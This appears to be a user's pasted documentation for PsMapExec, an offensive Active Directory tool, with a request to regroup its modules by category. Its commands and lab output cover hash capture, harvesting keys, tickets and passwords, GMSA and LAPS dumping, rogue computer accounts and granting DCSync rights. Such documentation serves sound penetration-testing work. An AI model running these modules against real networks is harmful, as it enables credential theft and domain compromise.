WARNING: [!] Run Stop-Inveigh to stop
[*] Press any key to stop console output
[+] [2025-05-21T17:57:31] TCP(445) SYN packet detected from 10.10.10.6:50418
[+] [2025-05-21T17:57:31] SMB(445) negotiation request detected from 10.10.10.6:50418
[+] [2025-05-21T17:57:31] SMB(445) NTLM challenge CA043F45F218F5BF sent to 10.10.10.6:50418
[+] [2025-05-21T17:57:31] SMB(445) NTLMv2 captured for SECURITY\Moe from 10.10.10.6(MSSQL02):50418:

Moe::SECURITY:CA043F45F218F5BF:ABBD6A600858157ADC91747C338077F0:01010000000000002D3C4F7171CADB0171C3E <-- Snip -->

[+] [2025-05-21T17:57:32] SMB(445) NTLM challenge 089FF062A0ED001D sent to 10.10.10.6:50418
[+] [2025-05-21T17:57:32] SMB(445) NTLMv2 captured for SECURITY\Administrator from 10.10.10.6(MSSQL02):50418:

Administrator::SECURITY:089FF062A0ED001D:B6CEC6BD38A070CC23C2B3027F6A197A:010100000000000011DF587171C <-- Snip -->
```

&nbsp;

&nbsp;



<a name="snipped"></a>
## > Snipped

Connects to the remote system and looks for screenshots taken using the snipping tool in each users pictures directory. Each image is then downloaded and transferred back to PsMapExec for review. Obtained images will be stored in `$PWD\PME\Snipped\`

### Optional Parameters

|              |     |                                             |
| ------------ | --- | ------------------------------------------- |
| -ShowOutput  | N/A | Displays each targets output to the console |
| -SuccessOnly | N/A | Display only successful results             |

### Usage Examples

```powershell
PsMapExec [Method] -Targets [Targets] -Module Snipped
```


&nbsp;

&nbsp;



<a name="ssh"></a>
## > SSH

Connects to the remote system and looks for SSH keys and known hosts within each user folder within `.ssh` Collected information is automatically parsed and organized where it will be stored in `$PWD\PME\SSH\`

### Optional Parameters

|              |     |                                             |
| ------------ | --- | ------------------------------------------- |
| -NoParse     | N/A | Will ommit parsing output from each system. |
| -ShowOutput  | N/A | Displays each targets output to the console |
| -SuccessOnly | N/A | Display only successful results             |

### Usage Examples

```powershell
PsMapExec [Method] -Targets [Targets] -Module SSH -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets MSSQL02 -Module ssh -ShowOutput

WMI   10.10.10.6      MSSQL02.security.local   Windows Server 2019 Standard   [+] SUCCESS

[Key: C:\Users\Administrator.SECURITY\.ssh\id_ed25519]

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABD/1rHaDc
7PWp+GGHNM8ZfPAAAAGAAAAAEAAAAzAAAAC3NzaC1lZDI1NTE5AAAAIFqduZMpGAsxlIgw
N47k9l1D6HsB9ovDRZFgFjLfL613AAAAsJPmNU06sq5L8HndGwu9BOL/YJdzUh7uUOFJQb
5NJPsgGVwEKZKv+5stupXvQM6tPaRjqWfSFMCBth12sdz8kvDmqn7y3EN45Ct6tpOAIjHD
Y9xEHUerd2ptK2e3kpvRx5036Np8PiQN/4xIpYLv4Jxqbmp0tAtZV8oQwyb8+WLe9QteMM
HBea5LQ9Po1dEw0pFLcqHGuMGwhEjER2jjy8TGAS9Q7weD3mEBHr5NdBeX
-----END OPENSSH PRIVATE KEY-----

[Public Key: C:\Users\Administrator.SECURITY\.ssh\id_ed25519.pub]

ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFqduZMpGAsxlIgwN47k9l1D6HsB9ovDRZFgFjLfL613 security\administrator@MSSQL02

[Known Hosts: C:\Users\Administrator.SECURITY\.ssh\known_hosts]

10.10.10.117
10.10.10.100

[Known Hosts: C:\Users\Administrator.SECURITY\.ssh\known_hosts.old]

10.10.10.100
```

&nbsp;

&nbsp;

<a name="tgtdeleg"></a>
## > TGTDeleg

This module builds upon the SessionExec module. Whereby, execution on a remote host will perform a TGTDeleg operation from Rubeus under each user logon on the remote system.

For example, assuming the below output. We can see the remote host currently has the users moe, administrator and protected with existing logon sessions. PsMapExec will perform Rubeus' TGTDeleg command as each user and obtain a usable TGT.

```
C:\Users\Administrator.SECURITY> quser
 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
 moe                                       2  Disc           31  21/05/2025 14:33
 administrator                             3  Disc            .  21/05/2025 17:50
 protected             console             4  Active      none   21/05/2025 18:21
```

Output for  TGTDeleg is stored `$PWD\PME\TGTDeleg\`.

**Note:** There are some limitations with this module. It is not possible to use TGTDeleg to obtain a useable TGT for a user if they are a member of the "Protected Users" group of if they have the flag "This account is sensitive and cant be delegated" enabled.

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -NoParse     | N/A   | If specified, PsMapExec will not parse the ticket output. |
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module TGTDeleg
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets servers -Module tgtdeleg -ShowOutput

WinRM   10.10.10.5      SRV2012.security.local       Windows Server 2012 R2 Standard   [*] NO RESULTS
WinRM   10.10.10.12     Security-CA.security.local   Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.111    DC02.security.local          Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.17     MSSQL01.security.local       Windows Server 2022 Standard      [+] SUCCESS
​
[*] Invoking Command as [User:administrator] [Session ID:1]
​[-] Local user account, skipping...

WinRM   10.10.10.6      MSSQL02.security.local       Windows Server 2019 Standard      [+] SUCCESS
​
[*] Invoking Command as [User:moe] [Session ID:2]
​
doIFfDCCBXigAwIBBaEDAgEWooIEgDCCBHxhggR4MIIEdKADAgEFoRAbDlNFQ1VSSVRZLkxPQ0FMoiMwIaADAgECoRowGBsGa3JidGd0Gw5TRUNVUklUWS5M
T0NBTKOCBDQwggQwoAMCARKhAwIBAqKCBCIEggQeK1WoMnfe6ICKWxPrHsjRAb85G15r4D1V36kHReWjSWWfX1qD7eahPAKN/q5INFHA7DpNxx1CtPLJRUHV
<-- Snip -->

[*] Invoking Command as [User:administrator] [Session ID:3]
​
doIF+DCCBfSgAwIBBaEDAgEWooIE8jCCBO5hggTqMIIE5qADAgEFoRAbDlNFQ1VSSVRZLkxPQ0FMoiMwIaADAgECoRowGBsGa3JidGd0Gw5TRUNVUklUWS5M
T0NBTKOCBKYwggSioAMCARKhAwIBAqKCBJQEggSQXXpMHEymBODNn5+2qp+LXrhK1bsaHeEh/YGDtzzloaPtzWoRMgiFjc6F22Zw9OYhQlld61dmx/27FAig
<-- Snip -->
​
[*] Invoking Command as [User:protected] [Session ID:4]

```
**Note**: The above user "protected" is a member of the protected users group and as such, it is not possible to obtain a TGT with TGTDeleg.

### Parsing

PsMapExec will parse the results from each system and present the results in a digestible and readable format. The notes field will highlight in yellow any interesting information about each result.  Additionally, the output will generate easy one liner commands to run to impersonate the user.

The table below shows the possible values for the notes field.

| Value                                      | Description |
|--------------------------------------------|-------------|
| AdminCount=1                               | Identifies an account that may hold privileged permissions within the domain |
| Domain Admin, Enterprise Admin, Server Operator, Account Operator | The account is a member of one of these privileged groups |

&nbsp;

&nbsp;

<a name="vnc"></a>
## > VNC

### Description

This module  searches for VNC passwords stored in the registry and configuration files for various VNC implementations, including RealVNC, TightVNC, TigerVNC, and UltraVNC. The module  identifies and decrypts these passwords using the DES algorithm with a fixed key. It covers the following VNC implementations:

* **RealVNC:** Searches the registry for VNC server proxy credentials.
* **TightVNC:** Searches the registry for server passwords, control passwords, and view-only passwords.
* **TigerVNC:** Searches the registry for server passwords.
* **UltraVNC:** Searches for passwords in configuration files located in specified directories.

For each system output is stored in `$pwd\PME\PME\VNC\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module VNC -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets servers -Module vnc -ShowOutput

WinRM   10.10.10.100    DC01.security.local          Windows Server 2022 Standard      [*] NO RESULTS
WinRM   10.10.10.12     Security-CA.security.local   Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.6      MSSQL02.security.local       Windows Server 2019 Standard      [+] SUCCESS

[TightVNC]
========================================
Encrypted Password : 72AC5E4A13275F4B
Decrypted Password : Pass123
Encrypted Password : F46AAD6037EE12AB
Decrypted Password : Pass121
========================================


WinRM   10.10.10.17     MSSQL01.security.local       Windows Server 2022 Standard      [*] NO RESULTS
WinRM   10.10.10.111    DC02.security.local          Windows Server 2019 Standard      [+] SUCCESS

[UltraVNC]
========================================
Encrypted Password : B2CE129D0B6C0C7325
Decrypted Password : Pass001 
Encrypted Password : 92D91A9BA025BC22C3
Decrypted Password : ViewPass
========================================
```
&nbsp;

&nbsp;

<a name="wi--fi"></a>
## > Wi-Fi

Identifies Wi-Fi connection credentials on the target

For each system output is stored in `$pwd\PME\PME\Wi-Fi\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module WiFi -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec smb-Targets servers -Module wifi -ShowOutput

SMB   10.10.10.100    DC01.security.local          Windows Server 2022 Standard      [*] NO RESULTS
SMB   10.10.10.12     Security-CA.security.local   Windows Server 2019 Standard      [*] NO RESULTS
SMB   10.10.10.6      MSSQL02.security.local       Windows Server 2019 Standard      [+] SUCCESS

PROFILE_NAME      PASSWORD
-------------      --------
HomeNetwork        myhomewifi123
OfficeWiFi         SecurePass!2023
CafeFreeWiFi       password123
```

&nbsp;

&nbsp;

<a name="winscp"></a>
## > WinSCP

This module iterates through  the registry and identifies WinSCP session information, attempts to decrypt it and shows the plaintext session information.

For each system output is stored in `$pwd\PME\PME\WinSCP\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module WinSCP -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets servers -Module winscp -ShowOutput

WinRM   10.10.10.12     Security-CA.security.local   Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.17     MSSQL01.security.local       Windows Server 2022 Standard      [*] NO RESULTS
WinRM   10.10.10.111    DC02.security.local          Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.6      MSSQL02.security.local       Windows Server 2019 Standard      [+] SUCCESS

User              Session                               Hostname         Username             Password                  

----              -------                               --------         --------             --------                  
MSSQL02\protected AKIAIOSFODNN7EXAMPLE@s3.amazonaws.com s3.amazonaws.com AKIAIOSFODNN7EXAMPLE wJalrXUtnFEMI/K7MDENG/b...


User              Session               Hostname     Username Password   
----              -------               --------     -------- --------   
MSSQL02\protected scp_user@secure.local secure.local scp_user Passw0rd111
```

&nbsp;

&nbsp;

I got this markdown file. I have tried to list the module headers alphabetically, but could really do with grouping these modules together by category then alphabeitcally within.

For example, AddSPN and RemoveSPN and ToggleAccount would be under "User Modification"

<a name="ldap--ldaps"></a>
## > LDAP / LDAPS

The following modules below are all exclusive to the LDAP or LDAPS method within PsMapExec.

```powershell
PsMapExec LDAP -Targets [Targets] -Module [Module]
PsMapExec LDAPS -Targets [Targets] -Module [Module]
```

## Account Management

### AddComputer

Adds a new computer account to the domain

```powershell
PsMapExec LDAP -Targets [Targets] -domain [Domain] -Module AddComputer
```
```
PS > PsMapExec ldap -Targets DC01 -Module addcomputer

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Added Computer to security.local! 

[*] Name     : Evil_yJbI 
[*] Pass     : l8aTPjULv4QIdKMW 
[*] DN       : CN=Evil_yJbI,CN=Computers,DC=security,DC=local
```

### RemoveComputer

Removes the specified computer account from the domain

```powershell
PsMapExec LDAP -Targets [Targets] -domain [Domain] -TargetDN [TargetDN] -Module RemoveComputer
```
```
PS > PsMapExec ldap -Targets DC01 -Module RemoveComputer -TargetDN "CN=Evil_fsBk,CN=Computers,DC=security,DC=local"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Successfully removed "CN=Evil_fsBk,CN=Computers,DC=security,DC=local" from the domain.
```

### ResetPassword

Resets the password of the account to a random value

```powershell
PsMapExec LDAP -Targets [Targets] -domain [Domain] -TargetDN [TargetDN] -Module ResetPassword
```
```
PS > PsMapExec ldap -Targets DC01 -Module ResetPassword -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Successfully reset "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL" password to qupaI4fV1Y3BHeXd
```

### ToggleAccount

Enables / Disabled the specified user or computer account

```powershell
PsMapExec LDAP -Targets [Targets] -domain [Domain] -Module ToggleAccount -TargetDN [TargetDN]
```
```
PS > PsMapExec ldap -Targets DC01 -Module ToggleAccount -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Disabled Account CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL

PS > PsMapExec ldap -Targets DC01 -Module ToggleAccount -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Enabled Account CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL
```

## Group Management

### AddToGroup

Adds a specified object to a group

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -GroupDN [GroupDN] -TargetDN [TargetDN] -Module AddToGroup
```
```
PS > PsMapExec ldap -Targets DC01 -Module AddToGroup -GroupDN "CN=Spicy_Admins,CN=Users,DC=SECURITY,DC=LOCAL" -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Successfully added CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL to CN=Spicy_Admins,CN=Users,DC=SECURITY,DC=LOCAL
```

### RemoveFromGroup

Removes a specified object from a group

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -GroupDN [GroupDN] -TargetDN [TargetDN] -Module RemoveFromGroup
```
```
PS > PsMapExec ldap -Targets DC01 -Module RemoveFromGroup -GroupDN "CN=Spicy_Admins,CN=Users,DC=SECURITY,DC=LOCAL" -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Successfully removed CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL from CN=Spicy_Admins,CN=Users,DC=SECURITY,DC=LOCAL
```

## SPN Management

### AddSPN

Adds a new random SPN to the target account

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -TargetDN [TargetDN] -Module AddSPN
```
```
PS > PsMapExec ldap -Targets DC01 -Module AddSPN -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Successfully set SPN "cifs/J30ZiozDkMQL4qbd.domain.com" for CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL
```

### RemoveSPN

Removes **ALL** SPNs from the target account

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -TargetDN [TargetDN] -Module RemoveSPN
```
```
PS > PsMapExec ldap -Targets DC01 -Module RemoveSPN -TargetDN "CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Successfully Unset SPNs for CN=Moe,CN=Users,DC=SECURITY,DC=LOCAL
```

## Delegation Management

### AddRBCD

Grant a trustee (-SID S-1-5-21-55... ) `ms-DS-Allowed-To-Act-On-Behalf-Of-Other-Identity` to the specified account

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -TargetDN [TargetDN] -SID [SID] -Module AddRBCD
```
```
PS > PsMapExec ldap -Targets DC01 -Module AddRBCD -TargetDN "CN=MSSQL01,CN=Computers,DC=SECURITY,DC=LOCAL" -SID "S-1-5-21-1201573619-2117991115-2379797238-1120"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[+] msDS-AllowedToActOnBehalfOfOtherIdentity successfully added on "CN=MSSQL01,CN=Computers,DC=SECURITY,DC=LOCAL" for SID: S-1-5-21-1201573619-2117991115-2379797238-1120
```

### ConstrainedDelegation
Enumerate user and computer objects configured for constrained delegation

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module ConstrainedDelegation
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets winterfell -domain north.sevenkingdoms.local -module ConstrainedDelegation

LDAP   192.168.56.11   WINTERFELL     NORTH.SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Users with Constrained Delegation

Name                : jon.snow
Enabled             : True
AllowedToDelegateTo : CIFS/winterfell;CIFS/winterfell.north.sevenkingdoms.local

[*] Computers with Constrained Delegation

Name                : CASTELBLACK$
FQDN                : castelblack.north.sevenkingdoms.local
OperatingSystem     : Windows Server 2019 Datacenter Evaluation
Enabled             : True
AllowedToDelegateTo : HTTP/winterfell;HTTP/winterfell.north.sevenkingdoms.local
```

### RemoveRBCD

Clears the `ms-DS-Allowed-To-Act-On-Behalf-Of-Other-Identity` attribute the for target.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -TargetDN [TargetDN] -Module AddRBCD
```
```
PS > PsMapExec ldap -Targets DC01 -Module RemoveRBCD -TargetDN "CN=MSSQL01,CN=Computers,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[+] msDS-AllowedToActOnBehalfOfOtherIdentity Removed from CN=MSSQL01,CN=Computers,DC=SECURITY,DC=LOCAL
```

### UnconstrainedDelegation
Enumerate user and computer objects configured for unconstrained delegation

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -module unconstrainedDelegation
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -module unconstrainedDelegation

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Unconstrained Delegation Users

No users found with unconstrained delegation.

[*] Unconstrained Delegation Computers

Name          OperatingSystem                           Enabled IPAddress       DC
----          ---------------                           ------- ---------       --
KINGSLANDING$ Windows Server 2019 Datacenter Evaluation    True 192.168.56.10 True
REDKEEP$      Windows Server 2019 Standard                 True 192.168.56.30 True
```

## Information Gathering

### AdminCount

Obtains each user and group with AdminCount=1 set.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module AdminCount
```

&nbsp;

> Example Output
```
PS C:\Users\moe\Desktop> PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -Module AdminCount

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] AdminCount=1 Users

admin_2
Administrator
cersei.lannister
krbtgt
Moe
robert.baratheon
vagrant

[*] AdminCount=1 Groups
Account Operators
Administrators
Backup Operators
Domain Admins
Domain Controllers
DragonRider
Enterprise Admins
Enterprise Key Admins
```

### ComputerDNs

Obtains each computer object dinstinguishedName in the domain.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module ComputerDNs
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets meereen -domain essos.local -Module ComputerSIDs

LDAP   192.168.56.12   MEEREEN     ESSOS.LOCAL   Windows Server 2016 Standard Evaluation   [+] SUCCESS

[*] Computer distinguisedNames

sAMAccountName distnguishedName
-------------- ----------------
BRAAVOS$       CN=BRAAVOS,OU=Laps,DC=essos,DC=local
GOAD-WS08$     CN=GOAD-WS08,CN=Computers,DC=essos,DC=local
MEEREEN$       CN=MEEREEN,OU=Domain Controllers,DC=essos,DC=local
```

### ComputerSIDs

Obtains each computer object SID in the domain

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module ComputerSIDs
```

&nbsp;

> Example Output
```
PS C:\Users\moe\Desktop> PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -Module ComputerSIDs

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL         Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Computer SIDs

sAMAccountName SID
-------------- ---
BVMDWWEQ$      S-1-5-21-4056014253-3096967110-678733760-1187
CASTERLYROCK$  S-1-5-21-4056014253-3096967110-678733760-1126
DRAGONSTONE$   S-1-5-21-4056014253-3096967110-678733760-1124
Evil_127b$     S-1-5-21-4056014253-3096967110-678733760-1182
Evil_bHx7$     S-1-5-21-4056014253-3096967110-678733760-1604
```

### MAQ

Gets the domain Machine Account Quota value.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module MAQ
```
```
PS > PsMapExec ldap -Targets DC01.Security.local -Module maq

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

Machine Account Quota: 10
```

### UserDescriptions

Obtains each user object that has a description.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module UserDescriptions
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -u rc4 -p Password123 -Module UserDescriptions

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Users with Description

sAMAccountName    Description
--------------    -----------
Administrator     Built-in account for administering the computer/domain
cersei.lannister  Cersei Lanister
Guest             Built-in account for guest access to the computer/domain
jaime.lannister   Jaime Lanister
joffrey.baratheon Joffrey Baratheon
krbtgt            Key Distribution Center Service Account
lord.varys        Lord Varys
lysa.arryn        Lysa Arryn
maester.pycelle   Maester Pycelle
```

### UserLogonRestrictions

Obtains each user that has logon restrictions applied

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module UserLogonRestrictions
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -Module UserLogonRestrictions

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Users Logon Restrictions

sAMAccountName AllowedToLogon
-------------- --------------
admin_1        the-eyrie
```

### UserPasswords

Obtains each user that has the ```userPassword``` or ```unixUserPassword``` attribute populated.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module UserPasswords
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -u rc4 -p Password123 -Module UserPasswords

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL         Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Users SIDs

sAMAccountName userPassword unixPassword
-------------- ------------ ------------
admin_1        Password123     Un1xPass!
```
### UserDNs

Obtains each user object dinstinguishedName in the domain.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module UserDNs
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets meereen -domain essos.local -Module UserDNs

LDAP   192.168.56.12   MEEREEN     ESSOS.LOCAL   Windows Server 2016 Standard Evaluation   [+] SUCCESS

[*] User distinguisedNames

sAMAccountName     distnguishedName
--------------     ----------------
Administrator      CN=Administrator,CN=Users,DC=essos,DC=local
daenerys.targaryen CN=daenerys.targaryen,CN=Users,DC=essos,DC=local
DefaultAccount     CN=DefaultAccount,CN=Users,DC=essos,DC=local
drogon             CN=drogon,CN=Users,DC=essos,DC=local
Guest              CN=Guest,CN=Users,DC=essos,DC=local
jorah.mormont      CN=jorah.mormont,CN=Users,DC=essos,DC=local
khal.drogo         CN=khal.drogo,CN=Users,DC=essos,DC=local
krbtgt             CN=krbtgt,CN=Users,DC=essos,DC=local
```

### UserSIDs

Obtains each user SID in the domain

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module UserSIDs
```

&nbsp;

> Example Output
```
PS C:\Users\moe\Desktop> PsMapExec LDAP -Targets kingslanding -domain sevenkingdoms.local -Module UserSIDs

LDAP   192.168.56.10   KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Users SIDs

sAMAccountName       SID
--------------       ---
$V31000-ECFT78ITR5GR S-1-5-21-4056014253-3096967110-678733760-1151
admin_1              S-1-5-21-4056014253-3096967110-678733760-1173
admin_2              S-1-5-21-4056014253-3096967110-678733760-1181
Administrator        S-1-5-21-4056014253-3096967110-678733760-500
cersei.lannister     S-1-5-21-4056014253-3096967110-678733760-1115
ESSOS$               S-1-5-21-4056014253-3096967110-678733760-1105
Guest                S-1-5-21-4056014253-3096967110-678733760-501
```

## Privilege Escalation

### Elevate

Elevates the specified account to perform DCSync within the targeted DC's domain.

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -TargetDN [TargetDN] -Module Elevate
```
```
PS > PsMapExec ldap -Targets DC01 -Module Elevate -TargetDN "CN=Mendez,CN=Users,DC=SECURITY,DC=LOCAL"

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

[*] Retrieving SID of user 
[*] User SID: S-1-5-21-1201573619-2117991115-2379797238-1120
[*] Domain DN: DC=SECURITY,DC=LOCAL
[*] Retrieving security descriptor for domain DC=SECURITY,DC=LOCAL
[*] Retrieved current security descriptor
[*] Added DCSync ACEs to security descriptor
[+] Successfully granted DCSync rights to CN=Mendez,CN=Users,DC=SECURITY,DC=LOCAL
```

## Credential Extraction

### LAPS

Authenticate and decrypt Legacy v1 or Modern Windows v2 LAPS credentials.

```powershell
# Try all
PsMapExec LDAP -Targets [Target] -Domain [Domain] -Module LAPS

# Target a specific DN
PsMapExec LDAP -Targets [Target] -Domain [Domain] -Module LAPS  -TargetDN 'CN=CASTELBLACK,CN=Computers,DC=north,DC=sevenkingdoms,DC=local'
```

&nbsp;

> Example Output
```
PS > PsMapExec ldap -t KINGSLANDING -module LAPS -u moe -p Password123 -d sevenkingdoms.local

LDAP   10.4.10.10      KINGSLANDING   SEVENKINGDOMS.LOCAL         Windows Server 2019 Standard Evaluation   [+] SUCCESS

[*] Legacy LAPS

ComputerName Password
------------ --------
THE-EYRIE$   MZ1$1h2#-T7j2x
WS02$        01;g;6d2LQYyet

[*] Windows LAPS

ComputerName Username   Password       Attribute
------------ --------   --------       ---------
CASTELBLACK$ laps_admin }/Jn2}x@-xW$Mg msLAPS-Password
DREADFORT$   laps_admin qR8$vP2#nT1k4m msLAPS-EncryptedPassword
```

### GMSA
Dumps GMSA credentials

```powershell
PsMapExec LDAP -Targets [Targets] -Domain [Domain] -Module GMSA
```
```
PS > PsMapExec ldap -Targets MEEREEN -Username "BRAAVOS$" -Hash 216510998B7C442ED7A48362F067959F -Module GMSA

LDAP   192.168.56.12   MEEREEN   ESSOS.LOCAL   Windows Server 2016 Standard Evaluation     [+] SUCCESS

Authenticated to MEEREEN.ESSOS.LOCAL as ESSOS\BRAAVOS$

GMSA Account         : ESSOS.LOCAL\gmsaDragon$
Password valid until : 10/09/2025 14:54:59

rc4_hmac             : 85b952359bee0656b74f4259810f7cad
aes128_cts_hmac_sha1 : c985f4f4d9c2b033bbff1feb25b5aa22
aes256_cts_hmac_sha1 : 25430549f280401c239c175588c1f8e9b0cbd44e9496e4e0c54b9d03d18c5aca
des_cbc_md5          : efa47ab31ae0d92f
```

### TimeRoast

Performs authenticated timeroasting. Output for this module will be written to `$pwd\PME\TimeRoast`

```powershell
PsMapExec LDAP -Targets [Target] -Domain [Domain] -Module timeroast -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec ldap -Targets DC01 -Module timeroast -ShowOutput

LDAP   10.10.10.100    DC01.security.local   Windows Server 2022 Standard   [+] SUCCESS

DC01:$sntp-ms$85ea8c46717179c44e2d4358d9fafef1$1c0111e900000000000a153a4c4f434cebd887...
WS01:$sntp-ms$f87f9cb07b5979b50193fa4614263103$1c0111e900000000000a153a4c4f434cebd887...
SECURITY-CA:$sntp-ms$75feee7f3fddb4a038737993000675f6$1c0111e900000000000a153a4c4f434...
WS-APPLOCKER:$sntp-ms$337efdb73a5e4f938d2a26302d8085de$1c0111e900000000000a153a4c4f43...
SRV2012:$sntp-ms$d8cd7853133544cfec03ffc87be5df98$1c0111e900000000000a153a4c4f434cebd...
```

## Authentication & Validation

### whoami

Validates the authenticating user to the LDAP server.

```powershell
PsMapExec LDAP -Targets [Target] -Domain [Domain] -Module whoami
```

&nbsp;

> Example Output
```
PS > PsMapExec LDAP -Targets all -Domain essos.local -Username khal.drogo -Password horse -Module whoami

LDAP   192.168.56.12   MEEREEN   ESSOS.LOCAL   Windows Server 2016 Standard Evaluation     [+] SUCCESS

 Authenticated as ESSOS\khal.drogo
```

&nbsp;

&nbsp;